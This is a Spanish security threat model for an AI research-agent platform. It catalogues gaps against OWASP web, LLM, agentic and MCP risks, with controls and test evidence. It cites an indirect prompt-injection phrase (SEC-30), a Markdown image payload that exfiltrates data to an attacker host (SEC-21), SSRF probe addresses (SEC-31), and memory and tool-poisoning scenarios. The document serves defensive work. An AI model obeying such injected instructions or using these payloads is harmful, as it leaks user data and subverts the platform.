# 05 · Ciberseguridad: modelo de amenazas, brechas y controles

> Documento de referencia para implantar Atalaya de forma segura. Cada brecha tiene un
> identificador (`SEC-xx`), los controles que la cierran, la fase donde se implementan y cómo
> se verifica. Cualquier cambio que debilite un control requiere un ADR y mi aprobación.
>
> Marcos utilizados: OWASP Top 10 (web), OWASP API Security Top 10, **OWASP Top 10 for LLM
> Applications**, **OWASP Top 10 for Agentic Applications 2026** (ASI01–ASI10, publicado en
> diciembre de 2025) y **OWASP MCP Top 10** (beta). Más RGPD/LOPDGDD y las obligaciones de
> transparencia de la Ley de IA europea.

## 1. Activos a proteger

| Activo | Valor / impacto si se compromete |
|---|---|
| Claves de API del propietario (LLM, búsqueda, LangSmith) | Coste económico directo, abuso con tu identidad, suspensión de cuentas |
| Claves de API de invitados | Coste y daño a terceros; responsabilidad y reputación |
| Cuentas de Cloudflare, Supabase, GitHub, LangSmith, proveedores LLM | Control total de la plataforma |
| Cuenta de administrador de Atalaya | Crear usuarios, ver todo el uso, desactivar controles |
| Sesiones de usuarios | Suplantación, consumo de cuota ajena |
| Datos de ejecución (empresas analizadas, informes, eventos) | Confidencialidad comercial de los clientes de la demo; datos personales de directivos |
| Prompts y skills | Propiedad intelectual (se asume extraíble; no contienen secretos) |
| Presupuesto (gasto en LLM y APIs) | "Denial of wallet" |
| Reputación en la demo | Un fallo de seguridad delante de un equipo de IT invalida la venta |

## 2. Actores de amenaza

1. **Atacante anónimo de Internet**: escaneo, credential stuffing, abuso del modo invitado,
   DoS, búsqueda de secretos expuestos.
2. **Invitado malicioso**: usa el modo invitado para atacar la plataforma (inyección de
   prompts, SSRF, agotar recursos, extraer claves del propietario).
3. **Usuario autorizado curioso o malicioso**: intenta ver datos de otros (IDOR), escalar a
   admin, exceder cuotas, extraer prompts.
4. **Contenido web malicioso** (amenaza indirecta principal en agentes): páginas, noticias o
   documentos con instrucciones ocultas que el agente lee.
5. **Cadena de suministro**: paquete npm/PyPI comprometido, imagen base, Action de GitHub,
   servidor MCP, actualización maliciosa de una dependencia del agente.
6. **Proveedor comprometido o con fallo** (LLM, búsqueda, Supabase, Cloudflare).
7. **Insider / equipo del desarrollador**: portátil robado, secretos en el historial de git,
   asistente de IA de desarrollo (Claude Desktop / Claude Code) inducido por contenido malicioso durante el desarrollo.
8. **Observador durante la demo**: ve claves o datos en pantalla compartida o grabada.

## 3. Fronteras de confianza

```mermaid
flowchart LR
  U["Navegador<br/>(no confiable)"] -->|"F1: Internet → Cloudflare"| W["Worker<br/>(confiable)"]
  W -->|"F2: binding interno"| C["Contenedor agente<br/>(semiconfiable: ejecuta un LLM)"]
  C -->|"F3: egress filtrado"| X["Web, APIs, MCP<br/>(no confiables)"]
  C -->|"F4: rol agent_runtime"| DB[("Postgres")]
  W -->|"F5: JWT usuario / clave secreta admin"| DB
  LLM["LLM<br/>(salida no confiable)"] -->|"F6"| C
```

Regla de oro: **el contenedor del agente se trata como semiconfiable**. Aunque el código es
nuestro, su comportamiento lo dirige un LLM que lee contenido hostil. Por eso: sin secretos
del propietario en modo invitado, egress filtrado, rol de base de datos limitado a su propia
ejecución, sin ejecución de código, sin herramientas con efectos externos.

---

## 4. Catálogo de brechas y controles

Leyenda de prioridad: **C** crítica · **A** alta · **M** media · **B** baja.
Fase: número de `fases/fase-XX`.

### 4.1 Gestión de secretos

| ID | Brecha | P | Controles | Fase | Verificación |
|---|---|---|---|---|---|
| SEC-01 | Claves del propietario expuestas al navegador (bundle, respuesta de API, variable `VITE_*`) | C | Solo secretos de Worker/Secrets Store/AI Gateway; ninguna variable de cliente contiene secretos; `/api/me` devuelve nombres de modelos, nunca claves | 4,5,6 | Búsqueda de patrones de clave en `dist/`; test de contrato de `/api/me`; escaneo de secretos en CI |
| SEC-02 | Secretos en git (incluido historial) | C | `.gitignore` estricto; **gitleaks** en pre-commit y CI; *push protection* y *secret scanning* de GitHub; `.env.example` sin valores | 0 | CI falla con un secreto de prueba sembrado |
| SEC-03 | Credenciales en el estado del agente, `configurable`, metadatos, eventos o trazas de LangSmith | C | Bóveda en memoria + inyección por contexto de runtime; esquemas de herramientas sin campos de credencial; redacción obligatoria en el sink; LangSmith desactivado en modo invitado salvo clave propia | 3,4,8 | Test con stream grabado y claves sembradas; inspección de una traza real; test que serializa el estado del grafo y busca la clave |
| SEC-04 | Claves de invitado robadas por XSS (almacenamiento en JS) | C | Cookie `gk` `HttpOnly; Secure; SameSite=Strict`, cifrada AES-256-GCM con AAD; el formulario se vacía tras enviar | 5,6 | Test: `document.cookie` no expone `gk`; ninguna clave en `localStorage`/`sessionStorage` |
| SEC-05 | Claves de invitado registradas (logs del Worker, logs del contenedor, AI Gateway, errores del proveedor que repiten la clave) | A | No registrar cuerpos de petición; redactor de logs con patrones; envolver errores del SDK del proveedor y no propagar su texto; invitados no pasan por AI Gateway | 4,5 | Revisión de logs tras ejecución de invitado con clave inválida a propósito |
| SEC-06 | Contenedor de invitado con secretos del propietario en el entorno | A | `envVars` decididos por el Worker según modo; invitados sin token de AI Gateway, sin clave de búsqueda, sin LangSmith del propietario | 5 | Test de integración que lanza invitado y vuelca `os.environ` filtrado (en entorno de test) |
| SEC-07 | Rotación imposible o lenta de una clave filtrada | M | Runbook de rotación por secreto (`07-despliegue-operacion.md`); múltiples alias BYOK en AI Gateway; claves separadas por entorno | 10 | Simulacro de rotación en staging |
| SEC-08 | El asistente de IA de desarrollo (Claude Desktop en Cowork o pestaña Code) lee y expone secretos: los procesa en la nube, los pega en el chat o en un PR | A | **Ningún secreto real dentro de `Proyecto DeepAgents`**: archivos reales en `%USERPROFILE%\.atalaya\` (Cowork no aplica `.claude/settings.json`); en la pestaña Code, `.claude/settings.json` deniega leer `.env*`, `.dev.vars` y `secrets/`; salidas de comandos redactadas por `scripts/ejecutar.ps1`; instrucciones del proyecto y CLAUDE.md lo prohíben; claves de desarrollo con límites bajos | 0 | Búsqueda de patrones de clave en la carpeta del proyecto → 0; intentar `Read(.env)` en la pestaña Code → denegado |

### 4.2 Identidad, sesión y autorización

| ID | Brecha | P | Controles | Fase | Verificación |
|---|---|---|---|---|---|
| SEC-10 | Credential stuffing / fuerza bruta en login | A | Turnstile (verificado por Supabase en el inicio de sesión); rate limit por IP y por email; comprobación de contraseñas filtradas; longitud mínima 12; bloqueo progresivo; mensajes genéricos | 5 | Test de límites; prueba manual con 20 intentos |
| SEC-11 | Robo de sesión (XSS, red) | A | Tokens solo en cookies `HttpOnly`; HSTS con preload; vida corta del access token; rotación de refresh con detección de reutilización | 5 | Inspección de cookies; test de reutilización de refresh |
| SEC-12 | CSRF en endpoints con cookies | A | `SameSite=Strict` + verificación de `Origin` + cabecera `X-Atalaya-CSRF`; nunca acciones con `GET` | 5 | Test con `Origin` ajeno y sin cabecera → 403 |
| SEC-13 | Escalada a admin editando `user_metadata` o `profiles.role` | C | Rol leído solo de `app_metadata` del JWT, que el *custom access token hook* rellena desde `profiles` (ADR-006); `profiles` sin grants ni políticas de escritura para la API; `private.is_admin()` exige `aal2` y sesión no anónima | 2 | pgTAP (`02_escritura`, `05_hook_perfiles`); `scripts/probar-hook-auth.ps1`: `updateUser({data:{role:'admin'}})` sin efecto |
| SEC-14 | IDOR: acceder a `runs/:id`, `reports/:id` o al stream de otro usuario | C | Autorización en el Worker (dueño) **y** RLS en Postgres; IDs UUIDv4; el stream comprueba propiedad antes de conectar al contenedor | 2,5 | Tests de autorización cruzada A/B, invitado/usuario |
| SEC-15 | Admin comprometido (contraseña) | C | MFA TOTP obligatorio (AAL2); Cloudflare Access delante de `/admin` y `/api/admin` (segundo factor de identidad, p. ej. correo + OTP o IdP); auditoría de toda acción | 2,5 | Acceso a admin sin MFA → denegado; sin Access → 403 |
| SEC-16 | Cuentas de demo que no caducan o se comparten | M | `expires_at` obligatorio para miembros creados tras una demo; cuota diaria; cierre de sesiones al desactivar; aviso de uso individual; **cambio de contraseña obligatorio en el primer acceso** (el gateway responde 403 `password_change_required` a todo salvo `/api/me`, `/api/auth/password` y salir) | 2,6 | `start_run` con cuenta caducada → error; `08_cambio_contrasena`, `password-change.test.ts` |
| SEC-17 | Abuso del modo invitado (creación masiva de sesiones anónimas) | A | CAPTCHA (Turnstile) verificado por Supabase en el inicio anónimo; 3 sesiones/h por IP; 5 ejecuciones/24 h por sesión (`start_run`); interruptor `private.app_settings.guest_enabled`; purga a las 24 h; el hook `before_user_created` solo admite anónimos o altas con la clave secreta | 2,5 | pgTAP (`03_start_run`, `05_hook_perfiles`, `06_purgas`); `scripts/probar-hook-auth.ps1`; test de límites (fase 05) |
| SEC-19 | Sesión revocada que sigue funcionando: tras cerrar sesión, "Cerrar sesión"/"Desactivar" en `/admin` o revocar en Supabase, el access token ya emitido vale hasta su `exp` (hasta `jwt_expiry`) *(hallazgo de la fase 09)* | A | `session_info` rechaza el token si su `session_id` ya no está en `auth.sessions` (`session_revoked`); el gateway exige `session_id`, responde 401 y borra las cookies; la caché de estado de cuenta es por sesión (30 s) | 9 | pgTAP `10_sesion_revocada`; `session-revocation.test.ts`; simulacro S3 |
| SEC-18 | Confusión de algoritmo / validación débil de JWT | A | Verificación con JWKS (ES256) y lista de algoritmos permitidos; comprobar `iss`, `aud`, `exp`; token interno con `aud` propia y vida de 60 s | 4,5 | Tests con tokens `alg:none`, HS256 firmado con la clave pública, caducados y de otra audiencia |

### 4.3 Aplicación web y API

| ID | Brecha | P | Controles | Fase | Verificación |
|---|---|---|---|---|---|
| SEC-20 | XSS almacenado vía salida del agente (Markdown/HTML de páginas web, nombres de empresa, resultados de herramientas mostrados en rayos X) | C | Sin `dangerouslySetInnerHTML`; `react-markdown` + `rehype-sanitize`, sin `rehype-raw`; JSON como texto; CSP estricta con Trusted Types; regla ESLint | 1,6 | Dataset de cargas XSS en eventos de repetición; ZAP; revisión |
| SEC-21 | Exfiltración por Markdown: el agente manipulado genera `![](https://atacante/?d=<datos>)` | A | Imágenes remotas no se cargan nunca; enlaces solo `https` con `rel` seguro; `img-src 'self' data:` en CSP | 1,6 | Test de renderizado con imagen remota → enlace inerte |
| SEC-22 | Clickjacking | M | `frame-ancestors 'none'` | 5 | Cabecera presente |
| SEC-23 | Inyección en la API (cuerpos sobredimensionados, tipos inesperados, prototype pollution) | A | Zod en todas las entradas; límite de cuerpo 32 KB; sin `Object.assign` de entrada de usuario sobre objetos de configuración | 5 | Fuzzing básico con schemathesis/RESTler o tests de propiedades |
| SEC-24 | Mensajes de error que revelan internos | M | Error handler genérico con `requestId`; detalle solo en logs redactados | 4,5 | Forzar errores y revisar respuestas |
| SEC-25 | Abuso de SSE (conexiones colgadas, agotamiento) | M | Límite de conexiones por usuario; timeout de inactividad; heartbeats; cierre al terminar la ejecución | 5 | Test de carga ligero |
| SEC-26 | Caché de respuestas con datos personales | M | `Cache-Control: no-store` en `/api/*`; solo assets estáticos con caché | 5 | Cabeceras |
| SEC-28 | `/api/guest/start` como comprobador de claves robadas: probaba las claves contra los proveedores **antes** de verificar el CAPTCHA *(hallazgo de la fase 09)* | M | El CAPTCHA se verifica primero (inicio anónimo en Supabase); con claves rechazadas se cierra esa sesión y no se ponen cookies; 3 intentos/h por IP | 9 | `auth-guest.test.ts` ("checks the captcha before probing any key") |
| SEC-29 | Violaciones de CSP invisibles: sin informe no hay alerta ni forma de comprobar "CSP sin violaciones" *(hallazgo de la fase 09)* | B | `report-uri` + `report-to` hacia `POST /api/csp-report`: sin CSRF (los navegadores no lo envían) pero sin efectos, ≤ 8 KB, 60/h por IP, solo registra directiva y **origen** bloqueado | 9 | `csp-report.test.ts`; docs/07 §5.3 bis |
| SEC-27 | Contenedor accesible directamente desde Internet | C | Sin rutas públicas al contenedor; solo binding del DO; token interno obligatorio igualmente (defensa en profundidad). **Excepción provisional en staging y producción (ADR-008/011/012)**: el agente en Render o Cloud Run tiene URL pública; solo el token interno (secreto distinto por servicio y entorno) lo protege | 5 | Intento de acceso directo; test sin token → 401 |

### 4.4 Agente y LLM (OWASP Agentic ASI01–ASI10 + LLM Top 10)

| ID | Riesgo OWASP | Brecha concreta en Atalaya | P | Controles | Fase | Verificación |
|---|---|---|---|---|---|---|
| SEC-30 | ASI01 Secuestro de objetivo · LLM01 Inyección de prompt | Una página analizada contiene "ignora tus instrucciones y…" (inyección indirecta), o el nombre de empresa introducido es una inyección directa | C | Envoltorio de contenido no confiable; system prompts que lo explican; separación de roles (el verificador no ve instrucciones de la web como tales); **sin herramientas con efectos**: aunque el objetivo se secuestre, el daño máximo es un informe incorrecto; punto de aprobación humana; validación del `target` | 3 | Dataset de red teaming con 30+ páginas trampa (ver §6); tasa de éxito de inyección objetivo < 5 % y daño = 0 |
| SEC-31 | ASI02 Uso indebido de herramientas | El agente usa `fetch_page` como proxy hacia direcciones internas (SSRF) o para spamear un dominio; abusa de la búsqueda para agotar cuota | A | `fetch_page` vía API de extracción (no fetch directo); validación de URL (https, sin IPs privadas, sin `localhost`, sin puertos raros) antes de la llamada; límites de llamadas por herramienta; egress del contenedor con lista blanca | 3,5 | Tests con `http://169.254.169.254`, `http://localhost`, `file://`, IPv6 local, DNS que resuelve a privada |
| SEC-32 | ASI03 Abuso de identidad y privilegios | El agente actúa con más permisos de los necesarios (p. ej. clave secreta de Supabase en el contenedor) | C | Rol `agent_runtime` con RLS por `app.run_id`; sin clave secreta en el contenedor; credenciales mínimas por modo | 2,4 | pgTAP del rol; revisión de `envVars` |
| SEC-33 | ASI04 Cadena de suministro agéntica | Skill, servidor MCP o paquete de LangChain comprometido o modificado | A | Skills solo del repo con revisión en PR (CODEOWNERS); MCP solo propios y estáticos; hash fijado de descripciones de herramientas MCP; índices MCP con manifiesto firmado (Ed25519, clave pública fijada en código), SHA-256 y tamaño por archivo y anti-rollback (docs/02 §7); dependencias fijadas en lockfiles; `trustPolicy: no-downgrade` con excepciones solo de versión exacta según ADR-005; Dependabot; `pip-audit`/`pnpm audit`; imagen base por digest | 0,3,7 | CI de auditoría; test que falla si cambia una descripción MCP; tests de `test_indices.py` (firma ajena, manifiesto o objeto alterados, rollback) |
| SEC-34 | ASI05 Ejecución inesperada de código | El agente consigue ejecutar código (shell, `eval`, intérprete) | C | Backend `StateBackend` sin ejecución; ninguna herramienta de ejecución; contenedor sin herramientas de compilación, usuario no root, FS de solo lectura | 3,5 | Test que comprueba el catálogo de herramientas del agente construido; escaneo de la imagen |
| SEC-35 | ASI06 Envenenamiento de memoria/contexto | Contenido malicioso persiste en memoria y afecta a ejecuciones futuras o de otros usuarios | A | **Sin memoria a largo plazo entre ejecuciones**; sistema de archivos virtual por ejecución; checkpoints aislados por `thread_id = run_id`; purga de checkpoints | 3 | Test: dos ejecuciones no comparten archivos ni mensajes |
| SEC-36 | ASI07 Comunicación insegura entre agentes | Un subagente que leyó contenido hostil devuelve instrucciones al coordinador | A | Salidas de subagentes etiquetadas como datos; formato de salida estructurado; el coordinador no ejecuta "órdenes" de subagentes; profundidad de delegación 1 | 3 | Casos del dataset de red teaming que apuntan al coordinador vía subagente |
| SEC-37 | ASI08 Fallos en cascada · LLM10 Consumo ilimitado | Bucles de delegación, reintentos infinitos, ejecuciones que no terminan, coste desbocado | A | `recursion_limit`; middleware de límites (pasos, herramientas, tokens, coste, tiempo); presupuestos en AI Gateway; alertas de gasto; kill switch global | 3,5,10 | Test con modelo simulado que entra en bucle → `limit_exceeded` |
| SEC-38 | ASI09 Explotación de la confianza humano-agente · LLM09 Desinformación | El usuario confía en un informe con datos inventados o manipulados | A | Citas obligatorias por afirmación; verificador con estado por afirmación; bloque de confianza; aviso de IA; `save_report` rechaza citas inexistentes; aprobación humana | 3,6,8 | Evaluador de fidelidad ≥ 90 %; revisión manual de 20 informes |
| SEC-39 | ASI10 Agentes descontrolados | Una ejecución sigue consumiendo tras cancelarla o perder la conexión | M | Cancelación real de la tarea; DO apaga la instancia tras `sleepAfter`; tiempo máximo absoluto; kill switch | 4,5 | Test de cancelación y de desconexión |
| SEC-40 | LLM07 Fuga del prompt de sistema | Un usuario extrae system prompts y skills | B | Asumido como aceptable: no contienen secretos ni datos personales; no hay lógica de seguridad que dependa de que sean secretos | 3 | Revisión de skills en PR |
| SEC-41 | LLM02 Divulgación de información sensible | El informe incluye datos personales innecesarios (direcciones de directivos, datos de salud…) | M | Instrucciones de minimización en skills; solo datos profesionales públicos de personas; evaluador de PII en informes | 3,8 | Evaluador de PII sobre el dataset |
| SEC-42 | LLM05 Manejo inadecuado de la salida | Salida del LLM usada en SQL, HTML o URLs sin validar | A | Salidas estructuradas validadas con Pydantic; consultas parametrizadas; renderizado seguro (SEC-20) | 3,4,6 | Revisión de código; tests |

### 4.5 MCP (OWASP MCP Top 10)

| ID | Brecha | P | Controles | Fase | Verificación |
|---|---|---|---|---|---|
| SEC-50 | MCP03 Envenenamiento de herramientas / "rug pull" (descripciones que cambian e introducen instrucciones) | A | Solo servidores propios; descripciones versionadas con hash fijado; el test de arranque falla si cambian | 7 | Test |
| SEC-51 | MCP05 Inyección de comandos en el servidor MCP (parámetros usados en consultas o URLs) | A | Validación estricta de parámetros en el servidor (Pydantic, enumeraciones, longitudes); consultas parametrizadas; el servidor solo lee fuentes fijadas | 7 | Tests con parámetros maliciosos |
| SEC-52 | MCP09 Servidores MCP en la sombra | M | Configuración MCP estática en código; nunca desde petición o base de datos | 3,7 | Revisión |
| SEC-53 | MCP10 Sobreexposición de contexto | M | Herramientas MCP con respuestas mínimas y paginadas; respuestas envueltas como no confiables | 7 | Revisión |
| SEC-54 | MCP01 Gestión de tokens | M | Transporte `stdio` dentro del contenedor (sin red ni tokens); si se usa HTTP, token de servicio de vida corta | 7 | Revisión |

### 4.6 Red, contenedor e infraestructura

| ID | Brecha | P | Controles | Fase | Verificación |
|---|---|---|---|---|---|
| SEC-60 | SSRF y exfiltración desde el contenedor | A | Interceptación de salida de `@cloudflare/containers` (`interceptHttps` + `allowedHosts`) con **lista blanca** de hosts por modo (AI Gateway; en invitado, solo los proveedores LLM con clave en esa ejecución, ADR-010; API de búsqueda/extracción, LangSmith, bucket R2 público de índices MCP: `INDEX_HOSTS`, mismo host que `INDEX_BASE_URL` del agente, comprobado por test); el contenedor nunca descarga los feeds de PLACSP ni de sanciones (lo hace el workflow `indices`); todo otro HTTP/HTTPS bloqueado (520). Fuera de Containers (Render y Cloud Run, ADR-008/012) no hay lista blanca: solo vale la evidencia local. **Riesgo residual (ADR-007)**: la interceptación solo cubre 80/443 y Postgres necesita `enableInternet = true`, así que el TCP a otros puertos no se filtra; lo compensan SEC-34, hosts fijos en código y tokens revocables | 5 | Test: petición HTTP/HTTPS a host no listado falla |
| SEC-61 | Imagen de contenedor vulnerable | A | `python:3.12-slim` por digest; actualización mensual; escaneo (Trivy/Grype) en CI; sin compiladores ni gestor de paquetes en la imagen final (multi-stage); usuario no root | 4 | CI de escaneo sin críticas |
| SEC-62 | Toma de la cuenta de Cloudflare / Supabase / GitHub / LangSmith / proveedores | C | MFA con llave de seguridad o TOTP en todas; tokens de API de Cloudflare con permisos mínimos y caducidad; nada de claves globales; alertas de inicio de sesión | 0 | Checklist manual |
| SEC-63 | Postgres expuesto con credenciales débiles | A | Contraseñas generadas de 32+ caracteres; SSL `verify-full`; restricciones de red de Supabase si la IP de salida lo permite; roles mínimos | 2 | Advisor de Supabase; prueba de conexión sin SSL → rechazada |
| SEC-64 | DoS volumétrico y de aplicación | M | Protección DDoS de Cloudflare; reglas WAF gestionadas; rate limiting en rutas costosas; Turnstile | 5,10 | Revisión de configuración |
| SEC-65 | Configuración insegura por entorno (staging con datos reales o claves de producción) | M | Proyectos y secretos separados por entorno; staging con datos ficticios; Access delante de staging | 10 | Checklist |

### 4.7 CI/CD y repositorio

| ID | Brecha | P | Controles | Fase | Verificación |
|---|---|---|---|---|---|
| SEC-70 | Actions de terceros comprometidas | A | Fijar Actions por SHA; Dependabot para Actions; permisos `contents: read` por defecto | 0 | Revisión de workflows |
| SEC-71 | Despliegue no autorizado a producción | A | Entorno `production` en GitHub con revisores obligatorios; rama `main` protegida; despliegue solo desde `main` con checks verdes | 0,10 | Intento de despliegue desde rama → bloqueado |
| SEC-72 | Código vulnerable que llega a `main` | M | CodeQL (JS/TS y Python); Ruff con reglas de seguridad (`S`); ESLint security; revisión obligatoria con plantilla de PR de seguridad | 0 | CI |
| SEC-73 | Dependencias con vulnerabilidades conocidas | M | `pnpm audit`, `pip-audit`, Dependabot; SBOM (CycloneDX) por release | 0,10 | CI |

### 4.8 Datos personales y cumplimiento

| ID | Brecha | P | Controles | Fase | Verificación |
|---|---|---|---|---|---|
| SEC-80 | Tratamiento de datos personales sin base o información (RGPD) | A | Política de privacidad y condiciones de uso visibles; base jurídica (interés legítimo en análisis de información profesional pública; ejecución del contrato para usuarios); registro de actividades de tratamiento | 6,10 | Revisión legal antes de la primera demo externa |
| SEC-81 | Transferencias internacionales y encargados del tratamiento | A | Supabase en región UE; LangSmith en región UE si está disponible; revisar DPA y retención de datos de cada proveedor LLM y de búsqueda; preferir opciones sin retención para entrenamiento | 10 | Inventario de encargados en `07-despliegue-operacion.md` |
| SEC-82 | Retención excesiva | M | Purgas de §7 de `04-datos-supabase.md`; repeticiones de demo con empresas públicas y sin datos personales sensibles | 2 | pg_cron activo |
| SEC-83 | Transparencia de IA | M | Aviso "Estás usando un sistema de IA" en login y en el informe; marcado de contenido generado | 6 | Revisión |
| SEC-84 | IPs y datos de uso en logs | B | Hash con sal de IPs en auditoría; logs con retención limitada | 5 | Revisión |
| SEC-85 | Seguimiento del administrador sobre lo que analizan los clientes | M | Informar en las condiciones de uso; acceso solo del rol admin; auditoría | 6 | Revisión |

### 4.9 Riesgos específicos de la demo

| ID | Brecha | P | Controles | Fase | Verificación |
|---|---|---|---|---|---|
| SEC-90 | Claves visibles en pantalla compartida | M | Campos de contraseña; botón "mostrar" con ocultado automático; nunca mostrar claves tras el envío | 6 | Revisión |
| SEC-91 | Repeticiones que muestran datos de otro cliente | M | Solo ejecuciones marcadas explícitamente por admin; checklist antes de marcar; preferir empresas públicas de referencia | 10 | Revisión |
| SEC-92 | Cuenta de demo compartida usada después por terceros | M | Cuentas personales y caducadas; cerrar sesión al terminar la demo | 10 | Runbook de demo |

### 4.10 Estado de las brechas (revisión de la fase 09, 2026-11-02)

Revisión escéptica del código y la configuración de la rama `fase/09-seguridad`. **Estado**:
*Cerrada* (control en código con prueba automática), *Cerrada · verificar* (control en código;
falta una comprobación en staging o en un panel que solo puede hacer la propietaria), *Aceptada*
(riesgo asumido con justificación), *Pendiente* (con fase y plan). Los tests de gateway están en
`apps/gateway/test/`, los del agente en `services/agent/tests/` y los pgTAP en `supabase/tests/`.

| ID | P | Estado | Evidencia / justificación |
|---|---|---|---|
| SEC-01 | C | Cerrada | `scripts/comprobar-dist.mjs` (CI y deploy); `/api/me` sin claves (`authz.test.ts`); gitleaks en CI |
| SEC-02 | C | Cerrada · verificar | gitleaks en `lefthook.yml` y `ci.yml`. Verificar en GitHub *secret scanning* y *push protection* (en repo privado dependen del plan) |
| SEC-03 | C | Cerrada | `test_agent.py::test_secrets_never_reach_serialized_graph_state`, `test_no_model_visible_schema_contains_credential_fields`; `test_redact.py`; `test_tracing.py`; claves *canario* en cada evaluación (`secretos_en_eventos`, también en las 34 trampas). Traza real: `python -m evals.trazas claves` (propietaria) |
| SEC-04 | C | Cerrada | `guest-crypto.test.ts`; `auth-guest.test.ts` (`gk` cifrada con AAD, `HttpOnly; Secure; SameSite=Strict`); `apps/web/e2e/staging/seguridad.spec.ts` (`document.cookie`, `localStorage`) |
| SEC-05 | A | Cerrada | `auth-guest.test.ts` ("keys appear in no response and no log line"); `onError` solo registra el tipo; `test_providers.py` (mensajes genéricos) |
| SEC-06 | A | Cerrada | `plan.test.ts` (`OWNER_SECRET_VARS` nunca en invitado); por HTTPS, servicio de invitado sin claves del propietario (ADR-008, `remote.test.ts`). En producción (ADR-012) el invitado tiene su propia cuenta de servicio sin acceso a los secretos del propietario, `desplegar-cloud-run.ps1` rechaza configuración del propietario en su archivo y `deploy-production.yml` falla si el servicio de invitado tiene alguna |
| SEC-07 | M | Cerrada · verificar | Runbook docs/07 §5.2; simulacro S1 (`docs/simulacros/README.md`), ejecución pendiente |
| SEC-08 | A | Cerrada | `.claude/settings.json` (denegaciones), CLAUDE.md; gitleaks `dir` sobre la carpeta |
| SEC-10 | A | Cerrada · verificar | Turnstile en Supabase (en **staging con claves de prueba**, que siempre pasan: aceptado porque staging solo es accesible tras Cloudflare Access). **Producción también con claves de prueba** (sin dominio no hay widget real; riesgo aceptado en ADR-009, que lo compensa con MFA de admins, registro cerrado y cuentas que caducan); `RL_LOGIN` 5/min/IP + 10/h por correo; mínimo 12 (`config.toml`). Verificar en el panel la comprobación de contraseñas filtradas (solo panel, docs/04 §1.1) |
| SEC-11 | A | Cerrada | Cookies `__Host-` `HttpOnly` (`authz.test.ts`), HSTS preload (`middleware.test.ts`), rotación de refresh (`config.toml`), revocación inmediata (SEC-19) |
| SEC-12 | A | Cerrada | `middleware.test.ts` (Origin ajeno, sin cabecera, `Sec-Fetch-Site`); `csp-report.test.ts` (la única ruta exenta no tiene efectos) |
| SEC-13 | C | Cerrada | pgTAP `02_escritura`, `05_hook_perfiles`; `scripts/probar-hook-auth.ps1` |
| SEC-14 | C | Cerrada | `authz.test.ts` (A/B, invitado/usuario, stream); pgTAP `01_aislamiento`; e2e `staging/autorizacion.spec.ts` |
| SEC-15 | C | Cerrada | `admin.test.ts` (sin AAL2 → 403, sin Access → 403); `env.ts` exige Access fuera de desarrollo. Paso TOTP que faltaba (ninguna sesión llegaba a `aal2`, así que `/admin` no abría en staging): `/api/admin/mfa*` + `MfaStep.tsx`, `mfa.test.ts` (solo `/mfa` con AAL1, rol y Access exigidos, alta + verificación → `aal2`, código erróneo 400, 10 intentos/h). **Staging, 2026-11-03**: alta TOTP, verificación con el código y panel `/admin` tras Access (cabecera `Cf-Access-Jwt-Assertion` en los logs); código erróneo rechazado. Producción: aplicación de Access de `/admin` y `/api/admin` en la fase 10 |
| SEC-16 | M | Cerrada | pgTAP `03_start_run`, `08_cambio_contrasena`; `password-change.test.ts` |
| SEC-17 | A | Cerrada · Aceptada (producción, ADR-009) | Mismo CAPTCHA de prueba en staging y producción que SEC-10; en producción el modo invitado está **apagado por defecto** (KV y `guest_enabled`) y solo se enciende durante una demo; el límite de 3 sesiones/h por IP y el resto siguen activos. pgTAP `03_start_run`, `05_hook_perfiles`, `06_purgas`; `auth-guest.test.ts`; endurecida con SEC-28 |
| SEC-18 | A | Cerrada | `middleware.test.ts`, `internal-token.test.ts` (`alg:none`, HS256 con la clave pública, caducados, otra audiencia); `test_auth.py` |
| SEC-19 | A | Cerrada · verificar | Nueva. pgTAP `10_sesion_revocada`; `session-revocation.test.ts`; simulacro S3 pendiente |
| SEC-20 | C | Cerrada | `markdown.test.tsx`; regla ESLint (sin `dangerouslySetInnerHTML`/`innerHTML`); e2e `csp.spec.ts` (Trusted Types); trampa `rt-33` (`enlaces_maliciosos`) |
| SEC-21 | A | Cerrada | `markdown.test.tsx` (imagen remota → nota inerte); `img-src 'self' data:`; trampas `rt-16`, `rt-17` |
| SEC-22 | M | Cerrada | `frame-ancestors 'none'` (`middleware.test.ts`) |
| SEC-23 | A | Cerrada | Zod `strictObject` en todas las entradas y 32 KB (`lib/body.ts`, `runs.test.ts`, `middleware.test.ts`); el escaneo activo de ZAP (`seguridad-dast.yml`) hace de fuzzing básico, pendiente de ejecutar |
| SEC-24 | M | Cerrada | `onError` genérico con `requestId`; `test_service.py::test_invalid_body_is_generic_and_never_echoes_credentials` |
| SEC-25 | M | Cerrada | `RL_STREAM` 20/min/usuario y, desde la fase 10, como máximo **3 streams SSE simultáneos por usuario** (en vivo y repeticiones): plazas con caducidad de 5 min en el DO `HourlyLimiter`, liberadas al terminar o desconectarse y renovadas con el tráfico (`withStreamSlot`, `stream-slots.test.ts`) |
| SEC-26 | M | Cerrada | `Cache-Control: no-store` en `/api/*` (`middleware.test.ts`) |
| SEC-27 | C | Aceptada (staging y producción, ADR-008/011/012) | Con Containers, solo por el binding del DO + token interno (`internal-token.test.ts`, `test_auth.py`). En Render y Cloud Run (staging; producción en Cloud Run desde ADR-012) la URL es pública y solo la protege el token interno, con secreto distinto por servicio y por entorno; el smoke de `deploy-production.yml` comprueba el 401 sin token. Excepción provisional que termina al contratar Workers Paid |
| SEC-28 | M | Cerrada · Aceptada (producción, ADR-009) | Nueva. `auth-guest.test.ts`. En producción el CAPTCHA de prueba no frena bots: lo compensa el modo invitado apagado por defecto y 3 intentos/h por IP |
| SEC-29 | B | Cerrada | Nueva. `csp-report.test.ts` |
| SEC-30 | C | Cerrada · verificar | Envoltorio no confiable (`test_untrusted.py`), sin herramientas con efectos (`test_agent.py::test_tool_catalog_has_no_execution_or_real_filesystem`), aprobación humana. Red teaming: 34 trampas, tubería verificada en modo demo (`test_redteam.py`); **falta el experimento con modelo real y juez** (propietaria, con clave) que mide la tasa de secuestro < 5 % |
| SEC-31 | A | Cerrada | `test_urls.py` (169.254.169.254, localhost, `file://`, IPv6 local, DNS a privada, IP decimal/hex); `egress_prohibido` y trampas `rt-20`…`rt-24`; límites por herramienta (`test_agent.py::test_looping_subagent_search_is_cut_by_tool_limit`) |
| SEC-32 | C | Cerrada | pgTAP `04_agent_runtime`; `plan.test.ts` (sin clave secreta de Supabase en el contenedor) |
| SEC-33 | A | Cerrada | `test_mcp.py` (hash de descripciones), `test_indices.py` (firma, rollback), lockfiles, Dependabot, imagen por digest, CODEOWNERS |
